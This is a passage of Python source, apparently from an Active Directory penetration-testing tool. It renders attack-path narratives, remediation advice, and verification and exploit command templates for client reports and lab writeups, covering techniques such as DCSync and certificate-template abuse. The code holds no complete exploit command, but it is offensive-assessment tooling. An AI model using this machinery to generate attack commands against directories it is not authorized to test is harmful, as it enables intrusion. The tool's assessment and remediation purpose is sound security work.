        "remediation_effort": entry.remediation_effort,
    }
    if isinstance(entry.verification, dict):
        for kind in ("verify", "exploit", "references", "gaps"):
            if kind in entry.verification:
                source[kind] = entry.verification[kind]
    return source


def localized_step_entry(
    entry: AttackStepCatalogEntry, lang: str | None = None
) -> AttackStepCatalogEntry:
    """``entry`` with the translation of ``lang`` (default: the active language) merged.

    Only prose changes: every command, URL, platform and builder marker of the
    verification block stays the English one. The source language returns
    ``entry`` itself.

    Raises:
        ValueError: ``lang`` is not a registered report language.
    """
    from adscan_core.reporting.i18n.catalog_overlay import localize_entry  # noqa: PLC0415

    source = step_translatable_source(entry)
    merged = localize_entry(_STEP_OVERLAY_CATALOG, entry.relation, source, lang)
    if merged is source:
        return entry
    verification = entry.verification
    if isinstance(verification, dict):
        verification = {
            **verification,
            **{kind: merged[kind] for kind in ("verify", "exploit", "references", "gaps") if kind in verification},
        }
    return replace(
        entry,
        narrative_template=merged["long"],
        short_narrative_template=merged["short"],
        remediation_steps=tuple(merged["remediation"]),
        description=merged["description"],
        remediation_effort=merged["remediation_effort"],
        verification=verification,
    )


def _localized_step_entry_for(relation: str) -> AttackStepCatalogEntry | None:
    """The catalog entry for a relation, in the active report language."""
    entry = get_attack_step_entry(relation)
    return localized_step_entry(entry) if entry is not None else None


#: A ``{name}`` slot in a narrative or remediation template. Anything else in
#: braces (a PowerShell script block, a hashtable, a filter) is literal text.
_STEP_TEMPLATE_SLOT = re.compile(r"\{([A-Za-z_][A-Za-z0-9_]*)\}")


def fill_step_template(template: str, placeholders: Mapping[str, str]) -> str:
    """Fill the ``{name}`` slots of a narrative or remediation template.

    The one substitution every step template goes through. It replaces only the
    slots ``placeholders`` names and leaves every other brace as written, so an
    author types a PowerShell block (``Where-Object { $_.Name }``, ``@{...}``)
    exactly as the client runs it, never doubled. ``str.format`` read those
    blocks as fields, raised, and the line only rendered through a fallback;
    the verify and exploit commands already substitute this way. One pass, so
    a value that itself carries braces is never substituted again. Locked by
    ``tests/unit/services/test_step_template_slots.py``.
    """
    # The spacing around a filled value is the language's rule, applied in one
    # place: a slot a Chinese fragment fills takes no space on its Han side.
    return fill_slots(template, _STEP_TEMPLATE_SLOT, placeholders)


def render_step_narrative(
    step: dict[str, Any],
    *,
    short: bool = False,
) -> str:
    """The step's narrative, followed by who ran it on this route when that is known.

    The technique prose comes from :func:`_render_step_technique_narrative`.
    When this route's own record of the step names an impersonated account or
    an account ADscan created (:func:`render_step_actor`), that sentence closes
    the narrative, in the long and the short form alike, so the report, the
    LITE report and the writeup all say who acted. A step with no narrative
    stays empty: the caller's fallback decides its prose.
    """
    narrative = _render_step_technique_narrative(step, short=short)
    if not narrative:
        return narrative
    actor = render_step_actor(step) if isinstance(step, dict) else ""
    if not actor or actor in narrative:
        return narrative
    return join_sentences((narrative.rstrip(), actor))


def _render_step_technique_narrative(
    step: dict[str, Any],
    *,
    short: bool = False,
) -> str:
    """Render a narrative sentence for a single attack-path step.

    Uses the step's relation to look up a catalog entry. If the entry has a
    ``narrative_template`` (or ``short_narrative_template`` when ``short=True``),
    placeholders are substituted from the step's details.

    ``short=True`` always yields a short form when there is any narrative at all.
    Where the catalog authors one it is used verbatim; otherwise the opening
    sentence of the technique's own long narrative is taken, which by the
    catalog's convention is the sentence naming this step's principals and
    target. Consumers rely on the short form to say "this route, these
    principals" while the mechanism is explained once elsewhere, so a technique
    without an authored one-liner must still compress — returning nothing there
    is what made a report print a full technique essay and a pointer telling the
    reader to go and read that same essay somewhere else.

    Args:
        step: Raw step dict with at least ``action``/``relation`` and optional
            ``details`` dict (from / to / display_to / template / etc.).
        short: If True, return the one-liner form.

    Returns:
        The rendered sentence, or an empty string when no template exists.
        Callers may fall back to legacy :func:`describe_attack_step`.
    """
    if not isinstance(step, dict):
        return ""
    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    entry = _localized_step_entry_for(str(relation_raw))
    if entry is None:
        return ""
    reach_sentence = _gpo_reach_step_sentence(step, str(relation_raw))
    if reach_sentence:
        # A writable GPO's step states its FULL reach, short and long alike: the
        # route shows one computer, and without the total a reader would infer
        # the GPO reaches only that one.
        return reach_sentence
    derive_from_long = False
    if short:
        tmpl = entry.short_narrative_template
        if not tmpl:
            tmpl = entry.narrative_template
            derive_from_long = True
    else:
        tmpl = entry.narrative_template
    if not tmpl:
        return ""
    placeholders = _prose_placeholders(_extract_step_placeholders(step))
    rendered = collapse_template_fallback(fill_step_template(tmpl, placeholders))
    # Derive the one-liner only after substitution: a placeholder can itself
    # contain a period (a hostname, an FQDN), so the sentence boundary is only
    # knowable once the real names are in place.
    return lead_sentence(rendered) if derive_from_long else rendered


def _gpo_reach_step_sentence(step: dict[str, Any], relation_raw: str) -> str:
    """The full-reach sentence of a ``GPOImmediateTask`` step, or ``""``.

    Read from the language-neutral view the reach edge carries in its notes
    (folded into the step's ``details``) and rendered now, in the report's
    language, through the shared SSOT
    (:mod:`adscan_core.reporting.gpo_reach_presentation`). ``""`` for any other
    relation or a step that carries no reach, so those render exactly as before.
    """
    from adscan_core.reporting.gpo_reach_presentation import (  # noqa: PLC0415
        GPO_REACH_RELATION,
        gpo_reach_sentence_from_view,
        reach_view_from_details,
    )

    if str(relation_raw or "").strip().lower().replace("_", "") != GPO_REACH_RELATION:
        return ""
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    view = reach_view_from_details(details)
    if view is None:
        return ""
    placeholders = _extract_step_placeholders(step)
    return gpo_reach_sentence_from_view(
        view,
        gpo_label=placeholders.get("source", ""),
        target_label=_step_host_label(step) or placeholders.get("target", ""),
    )


def render_step_actor(step: dict[str, Any]) -> str:
    """One sentence saying who ran this step ON THIS ROUTE, or "".

    Read from the route's own record of the step (``details["acted_as"]``,
    stamped per route), never from the shared edge notes, which the last route
    to run overwrites. Worded once for the report and the web by
    ``adscan_core.reporting.route_step_actor.route_step_actor_note``.
    """
    from adscan_core.reporting.route_step_actor import (  # noqa: PLC0415
        route_step_actor_note,
    )

    details = step.get("details") if isinstance(step, dict) else None
    return route_step_actor_note(details if isinstance(details, dict) else None)


def _step_host_label(step: dict[str, Any]) -> str:
    """The computer a step RUNS ON when that is not its target node, else "".

    A step whose target is a group keeps the host in its notes, the way an AD CS
    step keeps its template and CA: a GPO immediate task on a domain controller
    and an MSSQL SYSTEM escalation there target the domain's Administrators and
    carry ``target_host`` (label), ``target_host_samaccountname``,
    ``target_host_dnshostname`` and ``target_host_dn``. Prose that names "the
    computer" reads it from here, never from the target node. Humanized through
    the principal SSOT like every other name in client prose.
    """
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    label = str(details.get("target_host") or "").strip()
    if not label:
        return ""
    target_label = str(details.get("to") or details.get("target_label") or "").strip()
    if target_label and target_label.casefold() == label.casefold():
        return ""
    try:
        from adscan_core.reporting.principal_display import (  # noqa: PLC0415
            humanize_principal_for_prose,
        )

        return humanize_principal_for_prose(
            label=label,
            samaccountname=str(details.get("target_host_samaccountname") or "").strip(),
            kind="Computer",
            report_domain=str(details.get("domain") or "").strip(),
        )
    except Exception:  # noqa: BLE001 - a label never breaks a render
        return label.split("@", 1)[0].lower()


#: The prose fallback ``{template}`` takes when the step carries no template
#: name. Authored prose reads "certificate template {template}", so filling the
#: fallback in verbatim printed "certificate template the affected certificate
#: template" on the web's attack-step card and in the report.
_TEMPLATE_FALLBACK = "the affected certificate template"

#: Per report language, the words authored prose puts before ``{template}``
#: (matched case-insensitively, then the fallback phrase). A language without
#: an entry never collapses, which leaves the doubled phrase readable.
_TEMPLATE_FALLBACK_LEAD_INS: dict[str, str] = {
    "en": (
        r"\b(?:the\s+)?(?:(?:client authentication|enrollment-agent|schema V1|misconfigured)\s+)?"
        r"(?:certificate\s+)?template\s+"
    ),
    "es": (
        r"\b(?:la\s+)?plantilla(?:\s+de\s+(?:certificado(?:\s+mal\s+configurada)?"
        r"|autenticación\s+de\s+cliente|agente\s+de\s+inscripción|esquema\s+V1))?\s+"
    ),
}


def collapse_template_fallback(text: str) -> str:
    """Collapse "certificate template the affected certificate template".

    Only the fallback phrase is touched; a real template name is never altered.
    """
    from adscan_core.reporting.i18n.runtime import active_report_language  # noqa: PLC0415

    fallback = _prose.template_fallback()
    lead_in = _TEMPLATE_FALLBACK_LEAD_INS.get(active_report_language())
    if not lead_in or fallback not in text:
        return text
    doubled = re.compile(lead_in + re.escape(fallback), re.IGNORECASE)

    def _replace(match: re.Match[str]) -> str:
        # A sentence that opened on the doubled phrase ("Certificate template
        # the affected ...") keeps its capital.
        return fallback[:1].upper() + fallback[1:] if match.group(0)[:1].isupper() else fallback

    return doubled.sub(_replace, text)


def render_step_manual_command(step: dict[str, Any]) -> str:
    """Render the by-hand manual command for one attack-path step.

    Returns the catalog entry's ``manual_command`` with its placeholders
    substituted from the concrete step. Command ARGUMENTS interpolate the REAL,
    machine-resolvable identifiers (``{executing_principal}`` for the owned actor
    at a ``-u`` position, ``{target_identity}`` / ``{target_hostname}`` for the
    object / host acted on, ``{domain}`` / ``{dc_ip}`` / ``{netbios_domain}`` for
    the environment), never the humanized realm-qualified display label — a
    ``-u ACCOUNT OPERATORS@HTB.LOCAL@<domain>`` command is not runnable. The
    ``{source}`` / ``{target}`` display labels appear only in the intro prose,
    which this joined form omits. Secrets the learner supplies (``<password>``) and values with no
    scan-time source (``<ca_name>``, ``<attacker_ip>``, ``<user>``) stay as
    ``<…>`` angle-bracket fill-in tokens (not ``{}`` placeholders, so
    ``str.format`` leaves them untouched); an env placeholder with no value in
    ``details`` degrades to the same ``<…>`` fill-in.

    Returns an empty string when the relation is unknown or has no authored
    manual command (the didactic card then omits the "Try it by hand" section).
    Consumed by the didactic card and the lab writeup. The client report reads
    the structured :func:`render_step_verification` instead, which keeps each
    command's intro.
    """
    if not isinstance(step, dict):
        return ""
    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    entry = get_attack_step_entry(str(relation_raw))
    if entry is None or not entry.manual_command:
        return ""
    # Derived from the structured exploit block (one source for the report's
    # exploit commands, the didactic card and the writeup): the filled commands
    # only, one per line, no comment lines. The quote-aware substitution and the
    # object-class-aware ACL abuse both happen inside the structured renderer.
    return commands_text(_manual_command_items(render_step_verification(step)["exploit"]))


#: What a step out of an already-Tier-0-direct principal tells the client
#: INSTEAD of "remove it". Rendered against the step's own source, so the
#: sysadmin reads the name of the principal that legitimately holds the right
#: and knows where the real fix belongs. Client-facing prose: it lands verbatim
#: in the PDF deliverable and the web attack-path panel.
_STRUCTURAL_HIERARCHY_REMEDIATION: str = _prose.STRUCTURAL_HIERARCHY_REMEDIATION

#: Group-membership relations whose per-edge remediation removes a MEMBER (not a
#: right) from the target group — the family for which a dynamic well-known
#: identity target must NOT be told "remove the member".
_MEMBERSHIP_RELATIONS: frozenset[str] = frozenset({"memberof"})

#: What a membership step tells the client when the TARGET is a DYNAMIC identity
#: with no manageable member list (Everyone / Authenticated Users / Domain Users /
#: a logon-type group). "Remove {source} from {target}" is impossible — Windows
#: computes that membership at logon and there is no member list to edit — so the
#: advice redirects to the only real fix: scope what the identity is GRANTED.
#: Client-facing prose: lands verbatim in the PDF deliverable and the web panel.
_DYNAMIC_IDENTITY_MEMBERSHIP_REMEDIATION: tuple[str, ...] = (
    _prose.DYNAMIC_IDENTITY_MEMBERSHIP_REMEDIATION
)


def _step_source_is_tier0_direct(step: dict[str, Any]) -> bool:
    """Return whether this step's SOURCE is already a Tier 0 direct principal.

    Reads the ``source_privilege_tier`` the attack-path SSOT stamps into the
    step's ``details`` (``attack_graph_service.path_to_display_record``), which
    is the only place a graph NODE is available — a renderer downstream sees
    labels, and no label can tell you that a machine account is a domain
    controller.

    When the stamp is absent (a step synthesized from labels alone, or an older
    artifact) the source LABEL is graded through the same axis-1 taxonomy as a
    best-effort fallback, which still recognises the named control-plane
    principals (Domain Admins, Domain Controllers, BUILTIN\\Administrators,
    Enterprise Admins, krbtgt). Fails OPEN — an unresolvable source is treated
    as an ordinary principal, so a real finding never loses its remediation.
    """
    if not isinstance(step, dict):
        return False
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    stamped = str(
        (details.get("source_privilege_tier") if isinstance(details, dict) else None)
        or step.get("source_privilege_tier")
        or ""
    ).strip()
    try:
        from adscan_internal.services.compromise_class import (  # noqa: PLC0415
            PrivilegeTier,
            is_structural_hierarchy_source,
        )
    except Exception:  # noqa: BLE001 — never break rendering over a taxonomy import
        return False
    if stamped:
        return stamped == PrivilegeTier.TIER0_DIRECT.value
    source_label = _extract_step_placeholders(step).get("source") or ""
    if not source_label or source_label == _prose.source_fallback():
        return False
    return is_structural_hierarchy_source({"name": source_label})


def _is_membership_relation(relation: str) -> bool:
    """Return whether ``relation`` removes a group MEMBER (not a right)."""
    key = str(relation or "").strip().lower().replace("_", "").replace("-", "")
    return key in _MEMBERSHIP_RELATIONS


def _step_target_is_dynamic_identity(step: dict[str, Any]) -> bool:
    """Return whether the step's TARGET is a dynamic identity with no membership.

    Consults the stamped ``target_sid`` first (the invariant answer), falling
    back to the target LABEL for an older graph that carries none. Fails CLOSED
    (an unresolvable target is treated as a manageable group) so a real
    remove-from remediation is never wrongly suppressed.
    """
    if not isinstance(step, dict):
        return False
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    target_sid = (
        str(details.get("target_sid") or "").strip()
        if isinstance(details, dict)
        else ""
    )
    target_label = ""
    if isinstance(details, dict):
        target_label = str(details.get("to") or details.get("display_to") or "").strip()
    if not target_label:
        target_label = str(step.get("target") or step.get("to") or "").strip()
    try:
        from adscan_internal.services.well_known_principals import (
            principal_is_dynamic_identity,
        )

        return principal_is_dynamic_identity(sid=target_sid, label=target_label)
    except Exception:  # pragma: no cover — never break rendering over this
        return False


#: Origin prefix of the line that says THIS step needs no change because its
#: source is part of the Tier 0 control plane. It is a statement about one step,
#: not about the technique, so a technique-level summary must leave it out: at
#: that level it reads as "no change is required" immediately above the
#: instruction that revokes the right, which is the opposite of helpful.
STEP_SPECIFIC_REMEDIATION_ORIGIN_PREFIX: str = "structural_hierarchy:"


def remediation_origin_is_step_specific(origin: str) -> bool:
    """Whether a remediation bullet's origin only makes sense on its own step.

    A consumer that summarises a technique across its occurrences must drop
    these; a consumer rendering one step keeps them. (The SAR no longer has
    such a summary: it explains a technique at its first step.)
    """
    return str(origin or "").startswith(STEP_SPECIFIC_REMEDIATION_ORIGIN_PREFIX)


def render_step_remediation(step: dict[str, Any]) -> list[str]:
    """Render structured remediation steps for one attack-path step.

    Thin wrapper over :func:`render_step_remediation_items`, which is the SSOT.
    Use that one when the caller needs to know WHICH authored instruction each
    rendered bullet came from: two occurrences of the same technique render the
    same instruction with different object names, and a consumer that compares
    the rendered strings concludes they are different instructions.
    """
    return [rendered for _origin, rendered in render_step_remediation_items(step)]


def render_step_remediation_items(step: dict[str, Any]) -> list[tuple[str, str]]:
    """Return ``(origin, rendered)`` for every remediation bullet of one step.

    ``origin`` identifies the AUTHORED instruction the bullet came from: the
    unsubstituted template, tagged with the branch that produced it. It is a
    stable key, not client-facing text, and it is what lets a consumer tell "the
    same instruction about different objects" from "a different instruction".

    Why it exists. The report explains each technique once and states the change
    that closes it, then relies on the step cards for the per-principal detail.
    Deciding which bullets are common to every occurrence by comparing the
    RENDERED strings answers the wrong question: an instruction that names its
    objects renders differently every time, so the only bullets that survived
    were the ones naming nothing, which are the standing advice. For full
    control of an object that left the technique's only instruction as "audit
    the change", under a heading promising the fix, while the step cards two
    sections later correctly said that narrowing the right is the fix and
    auditing it is not. A reader working from the earlier section acted on the
    wrong one.

    Prefers the edge-specific, templated ``remediation_steps`` on the catalog
    entry (rendered against the step's source/target). When an entry has none —
    e.g. the ADCS ESC1-16 entries, which intentionally keep their remediation
    only in ``VULN_CATALOG`` (the technique-prose SSOT), not as per-edge steps —
    it falls back to the canonical static ``remediation`` from ``VULN_CATALOG``
    via the entry's ``vuln_key`` join, so NO vulnerability step in the report
    ever renders without remediation.

    The per-edge templates are the ones that interpolate ``{source}`` and say
    "remove it", so they are the ones a Tier-0-direct source must not receive.
    Every right such a principal holds and every group it belongs to is built-in
    AD hierarchy — Domain Controllers holds the replication extended rights
    because that IS replication, Domain Admins sits inside
    BUILTIN\\Administrators because Windows puts it there at the first DC
    promotion, and a DC computer account belongs to Domain Controllers because
    that is what makes it a DC. Rendering "Remove {source} from {target}" over
    those told the client to break their own directory. For such a step the
    per-edge templates are skipped in favour of a line that says the
    relationship is by design and points at the earlier step where the exposure
    actually lives, followed by the technique-level ``VULN_CATALOG``
    remediation, which never names the source and stays correct (DCSync's, for
    instance, is "restrict replication rights to Domain Controllers and
    authorised sync accounts" — the right advice, and the opposite of what the
    per-edge template said). A step that had no remediation to begin with gains
    none. The step keeps its narrative and stays visible in the chain, because
    that is how the chain works; only the advice changes. Same rule
    ``severity.compute_edge_severity`` applies as Rule 1 and CLAUDE.md
    § Nomenclature Standard states as hard rule 3.

    This function is the single source of truth for step remediation on every
    surface: the PDF deliverable calls it at render time, and the web reads the
    ``knowledge`` blocks that ``build_step_knowledge`` — which calls it — bakes
    into ``attack_paths_snapshot.json`` and ``attack_graph.json``.
    """
    if not isinstance(step, dict):
        return []
    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    english_entry = get_attack_step_entry(str(relation_raw))
    if english_entry is None:
        return []
    # Origins name the AUTHORED English instruction in every language, so a
    # consumer comparing them groups the same bullets whatever the report says.
    entry = localized_step_entry(english_entry)

    _rem_details = step.get("details") if isinstance(step.get("details"), dict) else {}
    _rem_domain = str(_rem_details.get("domain") or "").strip()

    def _fill_env(lines: list[tuple[str, str]]) -> list[tuple[str, str]]:
        """Resolve the assessed environment in a remediation line, then degrade the rest.

        A technique-level remediation is authored for the FINDING path, where the
        ``VULN_CATALOG`` personalizer resolves its canonical tokens from the
        finding's own objects. The attack-STEP path has no finding, so these
        lines used to render raw and a client's Security Assessment Report
        carried ``dsacls "<DOMAIN-DN>" /R "DOMAIN\\<TRUSTEE>"`` in the
        remediation of the technique that takes an ordinary account to the whole
        domain.

        Two halves, and they need opposite treatment. What the STEP knows is the
        assessed directory, so ``<domain>``, ``<DOMAIN-DN>`` and the ``DOMAIN\\``
        NT-account prefix are RESOLVED here: an admin pastes the real naming
        context and the flat name ``dsacls`` and ``NTAccount`` require. The
        object tokens name something only a finding pins, and on this path
        nothing can: a technique entry is shared across every step that uses it,
        several of which are legitimate Tier-0 holders, so filling a trustee
        from the step would name the wrong principal and contradict the
        structural-hierarchy line above it. Those degrade to the obvious fill-in
        the shared vocabulary declares.

        ``adscan_internal.pro`` cannot be imported from this LITE-safe module,
        which is why both halves live in ``adscan_core.reporting``: one
        vocabulary, read by the finding path and this one.
        """
        dn = domain_to_dn(_rem_domain) if _rem_domain else ""
        netbios = domain_to_netbios(_rem_domain) if _rem_domain else ""
        resolved: list[tuple[str, str]] = []
        for origin, line in lines:
            if _rem_domain:
                line = re.sub(r"<domain>", _rem_domain, line, flags=re.IGNORECASE)
                if dn:
                    line = re.sub(r"<domain-dn>", dn, line, flags=re.IGNORECASE)
                if netbios:
                    line = line.replace("DOMAIN\\", f"{netbios}\\")
            if trustee:
                line = re.sub(r"<trustee>", trustee, line, flags=re.IGNORECASE)
            if account:
                # Quoted per PowerShell context, exactly as the finding path does.
                line = substitute_powershell_value(line, "<ACCOUNT>", account)
            resolved.append((origin, degrade_canonical_tokens(line)))
        return resolved

    def _step_account() -> str:
        """The step's target as the account a technique line names, or ``""``.

        ``<ACCOUNT>`` is the subject of the finding: the account whose secret is
        exposed, roastable or reset. On a step that subject is the target, and
        it is named only when the directory says the target is a domain USER
        (its kind and its domain SID), never from the shape of its name. Anything
        else stays the obvious fill-in.
        """
        kind = str(_rem_details.get("target_kind") or "").strip().lower()
        sid = str(_rem_details.get("target_sid") or "").strip().upper()
        sam = str(_rem_details.get("target_samaccountname") or "").strip()
        if kind != "user" or not sam or not sid.startswith("S-1-5-21-"):
            return ""
        return sam.lower()

    account = _step_account()

    def _step_trustee() -> str:
        """The step's source as the holder a technique line names, or ``""``.

        Only for a step whose source is NOT part of the Tier 0 control plane (that
        branch drops holder lines instead), and only for a DOMAIN principal: its
        source is then exactly the principal holding the abused right, which is
        what ``<TRUSTEE>`` means. A well-known identity has no domain account to
        name after ``DOMAIN\\``, so it stays an obvious fill-in.
        """
        sid = str(_rem_details.get("source_sid") or "").strip().upper()
        sam = str(_rem_details.get("source_samaccountname") or "").strip()
        if not sam or not sid.startswith("S-1-5-21-"):
            return ""
        return sam.lower()

    trustee = "" if _step_source_is_tier0_direct(step) else _step_trustee()

    def _clean_bullet(value: Any) -> str:
        # VULN_CATALOG remediation lines carry a literal "[bullet] " marker; the
        # step renderer emits its own bullet, so strip the marker for parity
        # with the edge-specific remediation_steps.
        text = str(value).strip()
        if text.lower().startswith("[bullet]"):
            text = text[len("[bullet]") :].strip()
        return text

    def _technique_remediation(drop_holder_lines: bool = False) -> list[tuple[str, str]]:
        """Return the canonical static remediation from ``VULN_CATALOG``.

        Technique-level advice, joined by the entry's ``vuln_key``.

        ``drop_holder_lines`` is for a step whose holder is part of the Tier 0
        control plane. Some finding prose names a SPECIFIC holder through a
        canonical object token (DCSync: "Revoke the replication rights held by
        <TRUSTEE>"), because on the finding path that holder is the anomaly. On a
        step out of a domain controller the holder is inherent, so that line
        told the client to revoke a right from an unauthorised trustee that does
        not exist, under the line saying no change is required. Such lines are
        dropped there; the object-free standing advice stays.
        """
        def _items(prose: dict[str, Any]) -> list[Any]:
            remediation = prose.get("remediation")
            if isinstance(remediation, (list, tuple)):
                return list(remediation)
            return [remediation] if isinstance(remediation, str) else []

        vuln_key = getattr(entry, "vuln_key", None)
        english_items = _items(resolve_technique_prose(vuln_key, lang=SOURCE_LANGUAGE))
        items = _items(resolve_technique_prose(vuln_key))
        if len(items) != len(english_items):  # pragma: no cover - guard 4 keeps them positional
            items = english_items
        lines = [
            (f"vuln_catalog:{origin}", cleaned)
            for english_item, item in zip(english_items, items)
            if (origin := _clean_bullet(english_item))
            and (cleaned := _clean_bullet(item))
            and not (drop_holder_lines and names_finding_object(origin))
        ]
        return _fill_env(lines)

    if _step_source_is_tier0_direct(step):
        technique = _technique_remediation(drop_holder_lines=True)
        if not entry.remediation_steps and not technique:
            # Nothing was ever rendered for this step — do not invent an
            # explanation for advice that never existed.
            return []
        placeholders = _extract_step_placeholders(step)
        return [
            (
                f"{STEP_SPECIFIC_REMEDIATION_ORIGIN_PREFIX}"
                f"{_STRUCTURAL_HIERARCHY_REMEDIATION}",
                tr(
                    _STRUCTURAL_HIERARCHY_REMEDIATION,
                    source=placeholders.get("source") or _prose.this_principal(),
                ),
            ),
            *technique,
        ]

    # A group-membership step whose TARGET is a DYNAMIC well-known identity
    # (Everyone / Authenticated Users / Domain Users / a logon-type group) has no
    # manageable member list — the OS assigns that membership at logon, so "Remove
    # {source} from {target}" is an operation that does not exist. Redirect the
    # remediation to the only real fix: scope what the identity is GRANTED. A
    # MANAGEABLE group (Backup Operators, a custom Tier-2 group) keeps the standard
    # remove-from advice below, so least-privilege is never weakened for a group
    # that genuinely has an editable membership.
    if _is_membership_relation(str(relation_raw)) and _step_target_is_dynamic_identity(
        step
    ):
        placeholders = _extract_step_placeholders(step)
        return [
            (f"dynamic_identity:{line}", tr(line, **placeholders))
            for line in _DYNAMIC_IDENTITY_MEMBERSHIP_REMEDIATION
        ]

    if entry.remediation_steps:
        placeholders = _prose_placeholders(_extract_step_placeholders(step))
        rendered: list[tuple[str, str]] = []
        for english_item, item in zip(english_entry.remediation_steps, entry.remediation_steps):
            filled = fill_step_template(item, placeholders)
            rendered.append(
                (f"remediation_steps:{english_item}", collapse_template_fallback(filled))
            )
        return _fill_env(rendered)
    # Fallback: pull the canonical static remediation from VULN_CATALOG via the
    # vuln_key join (ADCS ESC* and any vuln-bearing edge without per-edge steps).
    return _technique_remediation()


def _render_verify_template(tmpl: str, placeholders: dict[str, str]) -> str:
    """Substitute step placeholders into a verification command template.

    Uses literal ``{token}`` replacement rather than ``str.format`` because
    verification commands legitimately contain shell/PowerShell brace blocks
    (``Where-Object { ... }``) that ``str.format`` would misparse. Routes through
    the quote-aware command substituter so a standalone spaced identifier
    (``get object "Exchange Trusted Subsystem"``) is quoted, while a token inside a
    quote / pattern context (``-like '*{source_identity}*'``) is left untouched.
    """
    return _substitute_command_template(tmpl, placeholders)


_VERIFICATION_TEMPLATE_CACHE: dict[str, dict[str, Any]] = {}


def verification_template_for_entry(entry: AttackStepCatalogEntry) -> dict[str, Any]:
    """The structured verification TEMPLATE for one catalog entry (unrendered).

    An authored ``verification`` block is returned as-is (normalized, plus its
    ``exploit_builder`` marker). An entry not migrated yet has its block DERIVED
    from the legacy free strings (``verify_windows`` / ``verify_linux`` / the
    didactic ``manual_command``) by the deterministic splitter in
    ``adscan_core.reporting.verification_model``, so every entry renders the same
    shape and no command ever carries a comment, migrated or not. Cached per
    relation; the catalog is immutable after import.
    """
    # Only the catalog's own entries are cached: a translated entry (same
    # relation, translated intros) must never read or write the English slot.
    cacheable = ATTACK_STEP_CATALOG.get(entry.relation) is entry
    cached = _VERIFICATION_TEMPLATE_CACHE.get(entry.relation) if cacheable else None
    if cached is not None:
        return cached
    if isinstance(entry.verification, dict):
        template = normalize_verification(entry.verification)
        builder = entry.verification.get("exploit_builder")
        if builder:
            template["exploit_builder"] = builder
        template["authored"] = True
    else:
        verify_win, refs_win = legacy_text_to_items(
            entry.verify_windows, platform="windows", audience="sysadmin"
        )
        verify_lin, refs_lin = legacy_text_to_items(
            entry.verify_linux, platform="linux", audience="pentester"
        )
        manual = entry.manual_command or ""
        builder = ""
        if "{acl_abuse_manual}" in manual:
            builder = _ACL_ABUSE_BUILDER
            manual = manual.replace("{acl_abuse_manual}", "")
        exploit, refs_exp = legacy_text_to_items(
            manual, platform="linux", audience="pentester"
        )
        template = normalize_verification(
            {
                "verify": verify_win + verify_lin,
                "exploit": exploit,
                "references": refs_win + refs_lin + refs_exp,
            }
        )
        if builder:
            template["exploit_builder"] = builder
        template["authored"] = False
    if cacheable:
        _VERIFICATION_TEMPLATE_CACHE[entry.relation] = template
    return template


def verification_is_authored(relation: str) -> bool:
    """Whether a relation's verification block is hand-authored (not derived)."""
    entry = get_attack_step_entry(relation)
    return bool(entry is not None and isinstance(entry.verification, dict))


def _render_command(template: str, placeholders: dict[str, str]) -> str:
    """Fill one command template; a canonical token left standing degrades.

    Never fills a secret: no placeholder value carries a credential (the
    placeholder SSOT has none), and an angle-bracket secret token
    (``<password>``) is left exactly as authored.
    """
    rendered = _substitute_command_template(template, placeholders)
    # A few catalog strings carry the authority as a literal fill-in
    # (``<ca_host>`` / ``<ca_name>``) rather than a ``{placeholder}``; when the
    # scan knows the value it is filled the same way.
    for token, key in (("<ca_host>", "ca_host"), ("<ca_name>", "ca_name")):
        value = str(placeholders.get(key) or "").strip()
        if value and not value.startswith("<") and token in rendered:
            rendered = rendered.replace(token, value)
    return degrade_canonical_tokens(rendered)


#: What an intro SENTENCE says when a value the command needs is unknown. A
#: ``<privileged_user>`` fill-in is right inside a command and wrong inside a
#: sentence, so prose reads the plain phrase instead.
_INTRO_FALLBACKS: dict[str, str] = _prose.INTRO_FALLBACKS


def _render_intro(template: str, placeholders: dict[str, str]) -> str:
    """Fill one intro (prose) template with the readable display values."""
    values: dict[str, str] = {}
    for key, value in placeholders.items():
        if value.startswith("<") and key in _INTRO_FALLBACKS:
            value = _prose.intro_fallback(key) or value
        values[key] = value
    # One pass through the shared slot fill, so the spacing around a value is
    # the language's (a Chinese fallback phrase takes no space on its Han side).
    return degrade_canonical_tokens(fill_slots(template, _STEP_TEMPLATE_SLOT, values))


def _step_principal_for(placeholders: dict[str, str]) -> Any:
    """The command-principal resolver for ONE attack-path step.

    The step's own source is the principal holding the right
    (``executing_principal``, already resolved by
    :func:`_executing_principal_value`: the owned executor, the source user or
    computer, the scan account for a broad group, a fill-in for any other
    group). A read-only command runs as the scan account. A local-admin or
    Domain Admin requirement is never proven at step level, so it keeps its
    fill-in. The rule itself lives in ``adscan_core.reporting.command_principal``.
    """
    from adscan_core.reporting.command_principal import (  # noqa: PLC0415
        FILL_IN_TOKENS,
        REQUIRES_SOURCE_PRINCIPAL,
        CommandPrincipal,
        requirement_base,
        requirement_text,
        resolve_command_principal,
    )

    executing = str(placeholders.get("executing_principal") or "").strip()
    auth_user = str(placeholders.get("auth_user") or "").strip()
    if auth_user.startswith("<"):
        auth_user = ""

    def _resolve(requires: str) -> Any:
        if requirement_base(requires) != REQUIRES_SOURCE_PRINCIPAL:
            return resolve_command_principal(requires, scan_principal=auth_user)
        if executing and not executing.startswith("<"):
            return CommandPrincipal(
                requires, executing, "", "source_principal", requirement_text(requires)
            )
        return CommandPrincipal(
            requires,
            "",
            executing or FILL_IN_TOKENS[REQUIRES_SOURCE_PRINCIPAL],
            "",
            requirement_text(requires),
        )

    return _resolve


def _render_verification_from_template(
    template: dict[str, Any],
    placeholders: dict[str, str],
    *,
    target_object_class: str,
    principal_for: Any = None,
    command_placeholders: dict[str, str] | None = None,
    with_methods: bool = False,
) -> dict[str, Any]:
    """Fill a structured template against one step's placeholders.

    ``principal_for`` resolves the account each command runs as from its
    declared ``requires`` (``adscan_core.reporting.command_principal``); it
    defaults to the step's own resolver. ``command_placeholders`` fill the
    COMMANDS (default: ``placeholders``): a translated render passes the
    source-language values so a prose fallback that lands in a command stays
    the English one, and a command is never translated.
    """
    command_values = command_placeholders if command_placeholders is not None else placeholders
    # A read-only verify query runs as the account the scan authenticated as,
    # so a legacy ``<user>`` fill-in in a VERIFY command takes that account when
    # the scan recorded it. Exploit commands keep their own principal.
    to_render: dict[str, Any] = {
        "verify": [
